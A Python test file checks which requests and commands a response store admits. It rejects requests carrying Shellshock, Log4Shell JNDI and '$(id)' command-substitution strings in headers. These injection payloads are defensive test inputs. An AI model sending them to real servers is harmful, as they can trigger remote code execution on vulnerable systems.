"""Tests of the rules for admission to the response store."""

from __future__ import annotations

import pytest
from admission import plain_command, plain_get, repeat_key

USUAL = {"Host": "a", "User-Agent": "curl/8.0", "Accept": "*/*", "X-Forwarded-For": "192.0.2.1", "Cookie": "a=b"}


def test_a_usual_get_is_stored() -> None:
    assert plain_get("GET", USUAL, b"", logged_in=False)


@pytest.mark.parametrize("change", [
    {"method": "POST"}, {"body": b"x"}, {"logged_in": True}, {"headers": {"X-Note": "say hello"}},
    {"headers": {"User-Agent": "() { :; }; echo hello"}}, {"headers": {"User-Agent": "${jndi:ldap://a.example/x}"}},
    {"headers": {"Cookie": "a=$(id)"}}])
def test_a_request_that_could_steer_the_page_is_not_stored(change: dict) -> None:
    asked = {"method": "GET", "headers": USUAL, "body": b"", "logged_in": False, **change}
    assert not plain_get(asked["method"], asked["headers"], asked["body"], logged_in=asked["logged_in"])


def test_only_the_first_plain_command_is_stored() -> None:
    assert plain_command("admin", [], "192.0.2.1", "uid=0(root)")
    assert not plain_command("admin", ["earlier command"], "192.0.2.1", "uid=0(root)")
    assert not plain_command("say hello", [], "192.0.2.1", "uid=0(root)")
    assert not plain_command("admin", [], "192.0.2.1", "SSH_CLIENT=192.0.2.1 40000 22")


def test_only_an_exact_repeat_has_the_same_key() -> None:
    def key(headers=USUAL, body=b"name=1", method="POST", logged_in=False):
        return repeat_key(method, headers, body, logged_in=logged_in)
    assert key() == key({**USUAL, "Host": "b"}) != ""
    assert len({key(), key(body=b"name=2"), key({**USUAL, "Accept": "text/html"}), key(logged_in=True)}) == 4
    assert key(method="GET") == ""
